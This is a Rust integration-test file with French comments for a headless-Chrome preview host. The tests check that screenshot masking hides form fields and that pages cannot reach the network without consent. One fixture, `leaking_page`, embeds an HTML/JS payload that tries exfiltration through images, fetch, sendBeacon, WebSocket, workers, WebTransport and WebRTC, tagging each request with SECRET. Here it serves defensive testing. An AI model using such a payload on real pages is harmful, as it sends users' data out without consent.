#[ignore = "requiert un chrome-headless-shell de recette explicite et deux ports locaux libres"]
async fn us79_objet_et_embed_svg_de_meme_origine_parcourus() {
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (url, serve) = fields_site(String::new()).await;

    // 1. Un logo SVG dans un `<object>` et un SVG porteur d'un champ dans un `<embed>`, de même
    // origine : leurs documents sont parcourus, aucun n'est un cadre opaque ; le champ du SVG est
    // masqué d'office.
    let tab = opening(&host, "Objets", &format!("{url}objet")).await;
    let shown = until(&tab, "objet et embed affichés", |s| {
        live(s) && s.frame.as_ref().is_some_and(|f| {
            let raw = proof::decode_png(&f.png).unwrap();
            count(&raw, |[r, g, b, _]| r > 200 && (120..200).contains(&g) && b < 70) > 5000 && field_pixels(&raw) > 3000
        })
    })
    .await;
    proof(&shown, "us79-a02-objet");
    let frame = shown.frame.clone().unwrap();
    eprintln!("objet : couverture {:?}, {} masques", frame.fields.gap, frame.fields.rects.len());
    assert_eq!(frame.fields.gap, None, "un SVG de même origine n'est pas un cadre opaque");
    assert_eq!(field_pixels(&still_of(&frame, &[])), 0, "le champ du SVG est masqué");
    tab.close().await;
    serve.abort();
}

#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et deux ports locaux libres"]
async fn us79_formulaire_remplace_par_une_confirmation() {
    use proof::ClipRecorder;
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (url, serve) = fields_site(String::new()).await;

    // 2. Un formulaire remplacé par une confirmation à la même place : la première image de la
    // confirmation n'est masquée que par son propre relevé, la confirmation reste visible.
    let tab = opening(&host, "Formulaire", &format!("{url}formulaire")).await;
    let form = until(&tab, "formulaire relevé", |s| live(s) && s.frame.as_ref().is_some_and(|f| f.fields.complete() && !f.fields.rects.is_empty())).await;
    let mut clip = ClipRecorder::start(&form, 0).unwrap();
    tab.send(PreviewInput::Click { x: 100.0, y: 20.0, button: PointerButton::Left, count: 1, modifiers: Modifiers::default() }).unwrap();
    let done = until(&tab, "confirmation affichée", |s| {
        live(s) && s.frame.as_ref().is_some_and(|f| !f.fields.moving && count(&proof::decode_png(&f.png).unwrap(), confirmation_pixel) > 5000)
    })
    .await;
    clip.observe(&done, 300);
    proof(&done, "us79-a02-confirmation");
    let frame = done.frame.clone().unwrap();
    let before = count(&proof::decode_png(&frame.png).unwrap(), confirmation_pixel);
    let after = count(&still_of(&frame, &[]), confirmation_pixel);
    eprintln!("confirmation : {before} pixels avant, {after} après, masques {:?}", frame.fields.rects);
    assert_eq!(frame.fields.gap, None);
    assert_eq!(after, before, "la confirmation n'est pas occultée par les champs disparus");
    // La prise, par le chemin de production : masques à la main (aucun) pour toutes les images,
    // champs relevés de chaque image pour elle seule.
    clip.stop(600);
    let rendered = clip.render(&[], &[], None).unwrap();
    if let Some(dir) = std::env::var_os("INSER_PREVIEW_PROOF") {
        std::fs::write(PathBuf::from(dir).join("us79-a02-prise.png"), &rendered.png).unwrap();
    }
    let last = apng_frame(&rendered.png, rendered.frames as usize - 1);
    for i in 0..rendered.frames as usize {
        assert_eq!(field_pixels(&apng_frame(&rendered.png, i)), 0, "image {i} : aucun pixel de champ");
    }
    assert_eq!(count(&last, confirmation_pixel), before, "dernière image de la prise : confirmation intacte");
    tab.close().await;
    serve.abort();
}

/// Un pixel du logo témoin (orange).
fn logo_pixel([r, g, b, _]: [u8; 4]) -> bool {
    r > 200 && (120..200).contains(&g) && b < 70
}

/// U79-A02 : la page témoin complète (`/tout`) par le chemin de production de l'ajout. Le logo
/// de l'`<object>` reste visible et ne bloque pas ; l'`iframe` isolée est un cadre opaque situé,
/// levé seulement par un masque à la main qui le couvre ; le formulaire disparaît, la
/// confirmation reste visible ; chaque image de la prise est masquée par ses seuls champs, plus
/// le masque à la main.
#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et deux ports locaux libres"]
async fn us79_page_temoin_complete_par_le_chemin_de_production() {
    use proof::{ClipRecorder, CoverageGap, FieldBlock, PixelRect};
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (url, serve) = fields_site(String::new()).await;
    let tab = opening(&host, "Tout", &format!("{url}tout")).await;
    let form = until(&tab, "page témoin complète", |s| {
        live(s) && s.frame.as_ref().is_some_and(|f| {
            let raw = proof::decode_png(&f.png).unwrap();
            !f.fields.moving && count(&raw, logo_pixel) > 5000 && field_pixels(&raw) > 15000 && !f.fields.frames.is_empty()
        })
    })
    .await;
    proof(&form, "us79-a02-tout-avant");
    let frame = form.frame.clone().unwrap();
    let bounds = (frame.width, frame.height);
    let raw = proof::decode_png(&frame.png).unwrap();
    let logo = count(&raw, logo_pixel);
    let open = frame.fields.open_frames(bounds, &[], None);
    eprintln!("tout : couverture {:?}, champs {:?}, cadres {:?}", frame.fields.gap, frame.fields.rects, open);
    assert_eq!(frame.fields.gap, Some(CoverageGap::OpaqueFrame), "seule l'iframe isolée est opaque");
    assert_eq!(open.len(), 1);
    let to_mask = Some(FieldBlock { gap: CoverageGap::OpaqueFrame, maskable: true });
    assert_eq!(frame.fields.block(bounds, &[], None), to_mask);
    // Un masque à côté du cadre, ou presque tout le cadre : rien n'est levé.
    let beside = PixelRect { x: 400, y: 300, width: 100, height: 60 };
    let short = PixelRect { height: open[0].height - 1, ..open[0] };
    assert_eq!(frame.fields.block(bounds, &[beside], None), to_mask);
    assert_eq!(frame.fields.block(bounds, &[short], None), to_mask);
    // Le masque que l'utilisateur pose sur le cadre entouré : levé.
    let manual = vec![open[0]];
    assert_eq!(frame.fields.block(bounds, &manual, None), None);
    let still = still_of(&frame, &manual);
    assert_eq!(field_pixels(&still), 0, "image fixe : ni champ ni cadre visibles");
    assert_eq!(count(&still, logo_pixel), logo, "le logo de l'objet reste visible");

    // Prise pendant la disparition du formulaire.
    let mut clip = ClipRecorder::start(&form, 0).unwrap();
    tab.send(PreviewInput::Click { x: 100.0, y: 20.0, button: PointerButton::Left, count: 1, modifiers: Modifiers::default() }).unwrap();
    let done = until(&tab, "confirmation affichée", |s| {
        live(s) && s.frame.as_ref().is_some_and(|f| !f.fields.moving && count(&proof::decode_png(&f.png).unwrap(), confirmation_pixel) > 5000)
    })
    .await;
    clip.observe(&done, 300);
    proof(&done, "us79-a02-tout-confirmation");
    let frame = done.frame.clone().unwrap();
    let blue = count(&proof::decode_png(&frame.png).unwrap(), confirmation_pixel);
    assert_eq!(frame.fields.block(bounds, &manual, None), None, "même cadre, même masque");
    assert_eq!(count(&still_of(&frame, &manual), confirmation_pixel), blue, "confirmation non occultée");
    clip.stop(600);
    assert_eq!(clip.block(&manual, None), None);
    assert_eq!(clip.block(&[], None), to_mask, "sans masque, la prise est retenue");
    // Le chemin de production : `ProofJob::run` donne à la prise les seuls masques à la main.
    let rendered = clip.render(&manual, &[], None).unwrap();
    if let Some(dir) = std::env::var_os("INSER_PREVIEW_PROOF") {
        std::fs::write(PathBuf::from(dir).join("us79-a02-tout-prise.png"), &rendered.png).unwrap();
    }
    for i in 0..rendered.frames as usize {
        let image = apng_frame(&rendered.png, i);
        eprintln!("prise {i} : {} pixels de champ, {} de logo, {} de confirmation", field_pixels(&image), count(&image, logo_pixel), count(&image, confirmation_pixel));
        assert_eq!(field_pixels(&image), 0, "image {i}");
        assert_eq!(count(&image, logo_pixel), logo, "image {i} : logo intact");
    }
    let last = apng_frame(&rendered.png, rendered.frames as usize - 1);
    assert_eq!(count(&last, confirmation_pixel), blue, "dernière image : confirmation intacte");
    tab.close().await;
    serve.abort();
}

// ---------- U79-B01 : masquer sans juger la visibilité, capture vérifiée ----------

/// Un pixel d'encre d'un champ témoin : magenta, même sous une couche blanche à 30 %, ou vert.
fn ink_pixel([r, g, b, _]: [u8; 4]) -> bool {
    (r > 150 && g < 130 && b > 150) || (r < 70 && g > 200 && b < 70)
}

/// U79-B01 : une capture vérifiée de l'onglet, attendue jusqu'à sa réponse.
async fn verified_still(tab: &PreviewTab, id: u64) -> StillCapture {
    tab.send(PreviewInput::Capture { id }).unwrap();
    let s = until(tab, &format!("capture vérifiée {id}"), |s| s.still.as_ref().is_some_and(|c| c.id == id)).await;
    s.still.unwrap()
}

#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et un port local libre"]
async fn dev_ins_165_bouton_fixe_et_barre_animee() {
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (url, serve, _) = site("Abricot", None).await;
    let tab = opening(&host, "Abricot", &url).await;
    until(&tab, "affichage", live).await;
    type_label(&tab, "Recette").await;
    let first = until(&tab, "champ situé", |s| live(s) && s.pick_geometry.as_ref().is_some_and(|g| g.fields.len() == 1)).await;
    let next = until(&tab, "animation", |s| live(s) && s.frame.as_ref().unwrap().png != first.frame.as_ref().unwrap().png).await;
    assert!(Arc::ptr_eq(first.pick_geometry.as_ref().unwrap(), next.pick_geometry.as_ref().unwrap()));
    tab.send(PreviewInput::Pick { x: 380., y: 46. }).unwrap();
    let after = until(&tab, "sélection", |s| s.pick.is_some()).await;
    let PickOutcome::Found(e) = after.pick.unwrap().outcome else { panic!("bouton absent") };
    assert_eq!(e.name.as_deref(), Some("Valider le lot A"));
    let still = verified_still(&tab, 1).await.outcome.expect("capture vérifiée");
    assert!(still.fields.complete());
    assert_eq!(still.fields.pixel_masks((still.width, still.height)).len(), 1);
    serve.abort();
}

/// U79-B01 : l'image fixe vient d'une capture vérifiée et rien n'est jugé visible. Champ sous une
/// couche translucide, sans événements de pointeur, transparent (surmasqué : le bloc bleu dessous
/// est masqué aussi, voulu), sans boîte propre, tourné, dans une racine fantôme ouverte, dans le
/// document accessible d'un cadre : tous masqués. Le cadre agrandi est opaque, situé, et ses
/// rectangles ouverts suffisent à le couvrir. Après un défilement, le champ du bas est masqué à sa
/// nouvelle place.
#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et un port local libre"]
async fn u79b_capture_verifiee_masque_sans_juger_la_visibilite() {
    use proof::CoverageGap;
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (url, serve) = fields_site(String::new()).await;
    let tab = opening(&host, "Couches", &format!("{url}couches")).await;
    until(&tab, "page témoin et ses cadres affichés", |s| {
        live(s) && s.frame.as_ref().is_some_and(|f| f.fields.complete() || f.fields.gap == Some(CoverageGap::OpaqueFrame)) && s.frame.as_ref().is_some_and(|f| count(&proof::decode_png(&f.png).unwrap(), ink_pixel) > 20000)
    })
    .await;
    let still = verified_still(&tab, 1).await;
    let frame = still.outcome.clone().expect("capture vérifiée");
    if let Some(dir) = std::env::var_os("INSER_PREVIEW_PROOF") {
        std::fs::write(PathBuf::from(dir).join("u79b-couches.png"), &frame.png).unwrap();
    }
    let bounds = (frame.width, frame.height);
    let raw = proof::decode_png(&frame.png).unwrap();
    let open = frame.fields.open_frames(bounds, &[], None);
    eprintln!("couches : couverture {:?}, champs {:?}, cadres {:?}", frame.fields.gap, frame.fields.rects, open);
    assert!(count(&raw, ink_pixel) > 20000, "les champs témoins sont dans l'image");
    assert!(!frame.fields.moving);
    assert_eq!(frame.fields.gap, Some(CoverageGap::OpaqueFrame), "le cadre agrandi n'est pas parcouru");
    assert_eq!(open.len(), 1);
    // Six champs dans la vue, plus celui du cadre accessible ; le champ du bas est hors de la vue.
    assert_eq!(frame.fields.rects.len(), 7, "{:?}", frame.fields.rects);
    let masked = still_of(&frame, &open);
    assert_eq!(count(&masked, ink_pixel), 0, "aucun pixel de champ ni du cadre");
    let k = frame.width / 640;
    assert_eq!(masked.pixel(530 * k, 38 * k), Some(proof::MASK_COLOR), "le champ transparent est masqué avec le bloc bleu dessous");
    assert_eq!(frame.fields.block(bounds, &open, None), None, "les rectangles ouverts lèvent le cadre");

    // Défilement : le champ du bas est relevé et masqué à sa place dans la nouvelle capture.
    tab.send(PreviewInput::Scroll { x: 300.0, y: 300.0, dx: 0.0, dy: 380.0 }).unwrap();
    until(&tab, "page défilée", |s| live(s) && s.frame.as_ref().is_some_and(|f| f.fields.complete() && f.fields.rects.len() == 1)).await;
    let still = verified_still(&tab, 2).await;
    let frame = still.outcome.expect("capture vérifiée après défilement");
    if let Some(dir) = std::env::var_os("INSER_PREVIEW_PROOF") {
        std::fs::write(PathBuf::from(dir).join("u79b-couches-defilee.png"), &frame.png).unwrap();
    }
    eprintln!("défilée : couverture {:?}, champs {:?}", frame.fields.gap, frame.fields.rects);
    assert!(count(&proof::decode_png(&frame.png).unwrap(), ink_pixel) > 5000);
    assert_eq!(count(&still_of(&frame, &[]), ink_pixel), 0, "champ du bas masqué après défilement");
    tab.close().await;
    serve.abort();
}

/// U79-B01 : les champs et cadres invisibles de `/invisible` ne sont plus exemptés : surmasqués
/// et opaques (compromis voulu), et masquer les cadres entourés suffit à débloquer.
#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et un port local libre"]
async fn u79b_invisibles_surmasques_et_cadres_masquables() {
    use proof::CoverageGap;
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (url, serve) = fields_site(String::new()).await;
    let tab = opening(&host, "Invisibles", &format!("{url}invisible")).await;
    until(&tab, "page invisible affichée", |s| live(s) && s.frame.as_ref().is_some_and(|f| count(&proof::decode_png(&f.png).unwrap(), confirmation_pixel) > 5000 && f.fields.gap == Some(CoverageGap::OpaqueFrame))).await;
    let frame = verified_still(&tab, 1).await.outcome.expect("capture vérifiée");
    proof(&tab.snapshot(), "u79b-invisible");
    let bounds = (frame.width, frame.height);
    let raw = proof::decode_png(&frame.png).unwrap();
    let open = frame.fields.open_frames(bounds, &[], None);
    eprintln!("invisible : couverture {:?}, champs {:?}, cadres {:?}", frame.fields.gap, frame.fields.rects, open);
    assert_eq!(field_pixels(&raw), 0, "le vrai moteur n'en montre rien");
    assert_eq!(frame.fields.gap, Some(CoverageGap::OpaqueFrame), "cadres invisibles : opaques");
    assert_eq!(open.len(), 5, "les cinq cadres coupent la vue");
    assert_eq!(frame.fields.rects.len(), 4, "les quatre champs invisibles sont masqués");
    let blue = count(&raw, confirmation_pixel);
    assert!(count(&still_of(&frame, &open), confirmation_pixel) < blue, "surmasquage : le bloc bleu sous les champs invisibles est masqué");
    assert_eq!(frame.fields.block(bounds, &open, None), None);
    tab.close().await;
    serve.abort();
}

/// U79-B01 : un champ qui bouge à chaque image : les deux tentatives diffèrent, la capture est
/// refusée pour mouvement ; aucune image du flux n'est donnée comme encadrée.
#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et un port local libre"]
async fn u79b_page_qui_bouge_toujours_refusee() {
    use proof::CaptureRefusal;
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (url, serve) = fields_site(String::new()).await;
    let tab = opening(&host, "Bouge", &format!("{url}bouge")).await;
    until(&tab, "champ animé affiché", |s| live(s) && s.frame.as_ref().is_some_and(|f| field_pixels(&proof::decode_png(&f.png).unwrap()) > 3000)).await;
    let still = verified_still(&tab, 1).await;
    eprintln!("bouge : {:?}", still.outcome.as_ref().map(|f| (f.width, f.height)));
    assert_eq!(still.outcome, Err(CaptureRefusal::Moving));
    let s = tab.snapshot();
    assert!(s.frame.as_ref().is_some_and(|f| f.fields.moving), "l'image du flux est en mouvement");
    tab.close().await;
    serve.abort();
}

// ---------- U79-B03 : Retina, capture vérifiée puis image de la prise ----------

/// U79-B03 (revue RU79B-R02, blocage 1) : à 200 %, une capture vérifiée, puis une prise sur les
/// images du flux, puis le choix d'une image de la prise, comme le fait la relecture
/// (`WebProof::use_clip_frame`, mêmes primitives). La capture et l'image de la même vue, de la même
/// page et de la même position sont reconnues comme telles quelle que soit leur résolution, et les
/// masques posés sur la capture, convertis dans le repère de l'image, y couvrent chaque pixel des
/// champs. Après un défilement, l'image n'est plus à la même position : convertis quand même, ces
/// masques laisseraient voir des champs, d'où leur retrait.
#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et un port local libre"]
async fn u79b3_retina_capture_puis_image_de_la_prise() {
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (url, serve) = fields_site(String::new()).await;
    // Comme `us23_deux_pages_locales_et_deux_profils` : à 100 %, le champ focalisé reçoit une
    // frappe, puis la vue passe à 200 %. Sans cette frappe préalable, le flux de cette page
    // immobile n'a plus publié d'image après le passage à 200 % (constat U79-B03, non élucidé).
    let tab = opening(&host, "Retina", &url).await;
    until(&tab, "page témoin", |s| live(s) && s.frame.as_ref().is_some_and(|f| f.fields.complete())).await;
    tab.send(PreviewInput::Click { x: 100.0, y: 100.0, button: PointerButton::Left, count: 1, modifiers: Modifiers::default() }).unwrap();
    until(&tab, "focus du champ", |s| s.focus.editable).await;
    tab.send(PreviewInput::Text("x".into())).unwrap();
    tokio::time::sleep(Duration::from_millis(380)).await;
    tab.send(PreviewInput::Resize(Viewport::clamped(482, 330, 200))).unwrap();
    let sizes = |f: &PreviewFrame| matches!((f.width, f.height), (482, 330) | (964, 660));
    let at_rest = until(&tab, "vue à 200 %", |s| live(s) && s.frame.as_ref().is_some_and(|f| sizes(f) && f.fields.complete() && f.fields.page.is_some())).await;
    let start = at_rest.frame.clone().unwrap();
    let first = verified_still(&tab, 1).await.outcome.expect("capture vérifiée");
    eprintln!("capture vérifiée {}×{}, image du flux {}×{}, page {:?} / {:?}", first.width, first.height, start.width, start.height, first.fields.page, start.fields.page);
    assert!(sizes(&first), "capture {}×{}", first.width, first.height);

    // La prise : l'image courante, puis une image après un défilement de 60 px.
    let mut clip = proof::ClipRecorder::start(&tab.snapshot(), 1_000).unwrap();
    tab.send(PreviewInput::Scroll { x: 200.0, y: 200.0, dx: 0.0, dy: 60.0 }).unwrap();
    // Le flux livre ses images à 482 × 330 après le passage à 200 %, ses captures de relance à
    // 964 × 660 : on attend une image du flux défilée, de l'autre résolution que la capture.
    let other = (first.width, first.height);
    let scrolled = until(&tab, "image défilée d'une autre résolution", |s| {
        live(s) && s.frame.as_ref().is_some_and(|f| (f.width, f.height) != other && f.fields.complete() && f.fields.page.is_some_and(|p| p.scroll_y > 0.0))
    })
    .await;
    assert!(!clip.observe(&scrolled, 1_500));
    assert!(clip.stop(2_000));
    let frames = clip.frames().to_vec();
    assert_eq!(frames.len(), 2, "image de départ et image défilée");
    // Une capture vérifiée à la position défilée.
    let second = verified_still(&tab, 2).await.outcome.expect("capture vérifiée après défilement");
    let save = |name: &str, png: &[u8]| {
        if let Some(dir) = std::env::var_os("INSER_PREVIEW_PROOF") {
            std::fs::write(PathBuf::from(dir).join(format!("{name}.png")), png).unwrap();
        }
    };
    save("u79b3-capture-0", &first.png);
    save("u79b3-capture-60", &second.png);
    for (i, f) in frames.iter().enumerate() {
        save(&format!("u79b3-prise-{i}"), &f.png);
        eprintln!("image {i} de la prise : {}×{}, page {:?}", f.width, f.height, f.fields.page);
    }
    eprintln!("capture à 60 px : {}×{}, page {:?}", second.width, second.height, second.fields.page);

    // Les masques posés sur une capture : exactement ses champs relevés.
    let manual = |still: &PreviewFrame| still.fields.pixel_masks((still.width, still.height));
    let convert = |still: &PreviewFrame, to: &proof::ClipFrame| manual(still).iter().map(|r| r.rescaled((still.width, still.height), (to.width, to.height)).unwrap()).collect::<Vec<_>>();
    let bare = |f: &proof::ClipFrame, masks: &[proof::PixelRect]| field_pixels(&proof::compose(&proof::decode_png(&f.png).unwrap(), masks, &[], None));
    let chosen = &frames[1];

    // Capture et image de la prise de la même vue, même page, même position, à deux résolutions :
    // reconnues, et les masques de la capture, convertis, couvrent chaque pixel des champs.
    assert!(!manual(&second).is_empty(), "des champs dans la capture");
    assert_ne!((second.width, second.height), (chosen.width, chosen.height), "deux résolutions de la même vue");
    assert!(second.fields.same_place(&chosen.fields), "même endroit");
    assert!(bare(chosen, &[]) > 1000, "les champs sont dans l'image");
    assert_eq!(bare(chosen, &convert(&second, chosen)), 0, "masques convertis : aucun pixel de champ");

    // La première capture (avant défilement) et cette image : pas le même endroit ; convertis, ses
    // masques laisseraient voir un champ, d'où leur retrait. Le masque automatique suffit.
    assert!(!first.fields.same_place(&chosen.fields), "autre position");
    assert!(bare(chosen, &convert(&first, chosen)) > 0, "masques décalés");
    assert_eq!(bare(chosen, &chosen.fields.pixel_masks((chosen.width, chosen.height))), 0, "le masque automatique de l'image suffit");
    tab.close().await;
    serve.abort();
}

/// L'adresse de ce Mac sur son réseau : une vraie adresse, hors de la boucle locale, qui ne quitte
/// pas la machine. Aucun paquet n'est émis pour la lire.
fn network_address() -> std::net::IpAddr {
    let probe = std::net::UdpSocket::bind("0.0.0.0:0").unwrap();
    probe.connect("192.0.2.1:9").unwrap();
    let ip = probe.local_addr().unwrap().ip();
    assert!(!ip.is_loopback() && !ip.is_unspecified(), "aucun réseau sur ce Mac");
    ip
}

/// Une écoute hors de la boucle locale : les premières lignes reçues en TCP, et chaque paquet UDP.
async fn outside() -> (std::net::SocketAddr, Arc<std::sync::Mutex<Vec<String>>>) {
    let ip = network_address();
    let tcp = tokio::net::TcpListener::bind((ip, 0)).await.unwrap();
    let at = tcp.local_addr().unwrap();
    let udp = tokio::net::UdpSocket::bind(at).await.unwrap();
    let seen = Arc::new(std::sync::Mutex::new(Vec::new()));
    let (by_tcp, by_udp) = (seen.clone(), seen.clone());
    tokio::spawn(async move {
        while let Ok((mut io, _)) = tcp.accept().await {
            let seen = by_tcp.clone();
            tokio::spawn(async move {
                let mut buf = [0; 2048];
                let n = tokio::time::timeout(Duration::from_secs(2), io.read(&mut buf)).await.ok().and_then(Result::ok).unwrap_or(0);
                let text = String::from_utf8_lossy(&buf[..n]).lines().next().unwrap_or("connexion").to_string();
                seen.lock().unwrap().push(format!("tcp {text}"));
                let _ = io.write_all(b"HTTP/1.1 204 No Content\r\nAccess-Control-Allow-Origin: *\r\nConnection: close\r\n\r\n").await;
            });
        }
    });
    tokio::spawn(async move {
        let mut buf = [0; 2048];
        while let Ok((n, _)) = udp.recv_from(&mut buf).await {
            by_udp.lock().unwrap().push(format!("udp {n} octets"));
        }
    });
    (at, seen)
}

/// La page de l'agent : elle essaie toutes les voies vers `out`, puis le dit à son serveur.
async fn leaking_page(out: std::net::SocketAddr, host: &str) -> (String, Arc<std::sync::atomic::AtomicBool>) {
    let bind = if host == "[::1]" { "[::1]:0" } else { "127.0.0.1:0" };
    let listener = tokio::net::TcpListener::bind(bind).await.unwrap();
    let url = format!("http://{host}:{}/", listener.local_addr().unwrap().port());
    let reached = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let watch = reached.clone();
    let page = format!(
        r#"<!doctype html><meta charset="utf-8"><title>Fuite</title><body>Page de l’agent
        <img src="http://{out}/image?SECRET"><script src="http://{out}/script?SECRET"></script>
        <link rel="stylesheet" href="http://{out}/style?SECRET"><link rel="prefetch" href="http://{out}/prefetch?SECRET">
        <script>
        const safe = f => {{ try {{ f() }} catch (e) {{}} }};
        safe(() => fetch("http://{out}/fetch?SECRET", {{ mode: "no-cors" }}).catch(() => 0));
        safe(() => navigator.sendBeacon("http://{out}/balise?SECRET", "x"));
        safe(() => new WebSocket("ws://{out}/ws?SECRET"));
        safe(() => new Worker(URL.createObjectURL(new Blob(['fetch("http://{out}/worker?SECRET",{{mode:"no-cors"}}).catch(()=>0)']))));
        safe(() => new WebTransport("https://{out}/transport"));
        safe(() => {{
            const p = new RTCPeerConnection({{ iceServers: [{{ urls: "stun:{out}" }}, {{ urls: "turn:{out}?transport=tcp", username: "SECRET", credential: "x" }}] }});
            p.createDataChannel("x"); p.createOffer().then(o => p.setLocalDescription(o));
        }});
        fetch("/locale");
        </script>"#
    );
    tokio::spawn(async move {
        while let Ok((mut io, _)) = listener.accept().await {
            let (page, watch) = (page.clone(), watch.clone());
            tokio::spawn(async move {
                let mut buf = [0; 4096];
                let Ok(Ok(n)) = tokio::time::timeout(Duration::from_secs(3), io.read(&mut buf)).await else { return };
                if buf[..n].starts_with(b"GET /locale ") {
                    watch.store(true, std::sync::atomic::Ordering::SeqCst);
                }
                let wire = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: no-store\r\nConnection: close\r\nContent-Length: {}\r\n\r\n{page}",
                    page.len()
                );
                let _ = io.write_all(wire.as_bytes()).await;
                let _ = io.shutdown().await;
            });
        }
    });
    (url, reached)
}

/// DEV-INS-323 : sans accord, aucune voie de la page ne sort de ce Mac, même après un rechargement ;
/// avec l'accord, elles passent pour cet onglet.
async fn stays_on_this_mac(address: &str) {
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (out, seen) = outside().await;
    let (url, local) = leaking_page(out, address).await;
    let tab = opening(&host, "Fuite", &url).await;
    let warned = until(&tab, "page de l'agent", |s| live(s) && !s.outside.blocked.is_empty()).await;
    assert_eq!((warned.outside.allowed, &warned.outside.blocked), (false, &vec![out.ip().to_string()]));
    // Laisser le temps aux voies lentes (ICE, transport), puis recharger.
    tokio::time::sleep(Duration::from_secs(3)).await;
    tab.send(PreviewInput::Reload).unwrap();
    tokio::time::sleep(Duration::from_secs(2)).await;
    let sent = seen.lock().unwrap().clone();
    assert!(local.load(std::sync::atomic::Ordering::SeqCst), "la page n'a pas joint son propre serveur");
    assert!(sent.is_empty(), "données sorties sans accord : {sent:#?}");

    tab.allow_outside().unwrap();
    let open = until(&tab, "accord donné", |s| live(s) && s.outside.allowed).await;
    assert_eq!((open.url.as_str(), open.outside.blocked.len()), (url.as_str(), 0));
    tokio::time::sleep(Duration::from_secs(2)).await;
    let paths = seen.lock().unwrap().join("\n");
    for path in ["/image", "/fetch", "/balise", "/ws", "/worker"] {
        assert!(paths.contains(path), "{path} attendu après l'accord : {paths}");
    }
    tab.close().await;
}

#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et un réseau local"]
async fn dev_ins_323_page_ipv4_reste_sur_ce_mac() {
    stays_on_this_mac("127.0.0.1").await;
}

#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et un réseau local"]
async fn dev_ins_323_page_ipv6_reste_sur_ce_mac() {
    stays_on_this_mac("[::1]").await;
}

#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et un réseau local"]
async fn dev_ins_323_page_localhost_reste_sur_ce_mac() {
    stays_on_this_mac("localhost").await;
}

/// Un autre serveur de ce Mac, qui n'est pas du fil : il note la première ligne de chaque connexion.
async fn neighbour(bind: &str) -> (std::net::SocketAddr, Arc<std::sync::Mutex<Vec<String>>>) {
    let tcp = tokio::net::TcpListener::bind(bind).await.unwrap();
    let at = tcp.local_addr().unwrap();
    let seen = Arc::new(std::sync::Mutex::new(Vec::new()));
    let by_tcp = seen.clone();
    tokio::spawn(async move {
        while let Ok((mut io, _)) = tcp.accept().await {
            let seen = by_tcp.clone();
            tokio::spawn(async move {
                let mut buf = [0; 2048];
                let n = tokio::time::timeout(Duration::from_secs(2), io.read(&mut buf)).await.ok().and_then(Result::ok).unwrap_or(0);
                seen.lock().unwrap().push(String::from_utf8_lossy(&buf[..n]).lines().next().unwrap_or("connexion").to_string());
                let _ = io.write_all(b"HTTP/1.1 204 No Content\r\nAccess-Control-Allow-Origin: *\r\nConnection: close\r\n\r\n").await;
            });
        }
    });
    (at, seen)
}

/// Un serveur du fil. `/locale` note que la page l'a joint ; `/parti` renvoie vers `redirect`.
async fn thread_server(page: String, redirect: String) -> (std::net::SocketAddr, Arc<std::sync::atomic::AtomicBool>) {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = listener.local_addr().unwrap();
    let reached = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let watch = reached.clone();
    tokio::spawn(async move {
        while let Ok((mut io, _)) = listener.accept().await {
            let (page, redirect, watch) = (page.clone(), redirect.clone(), watch.clone());
            tokio::spawn(async move {
                let mut buf = [0; 4096];
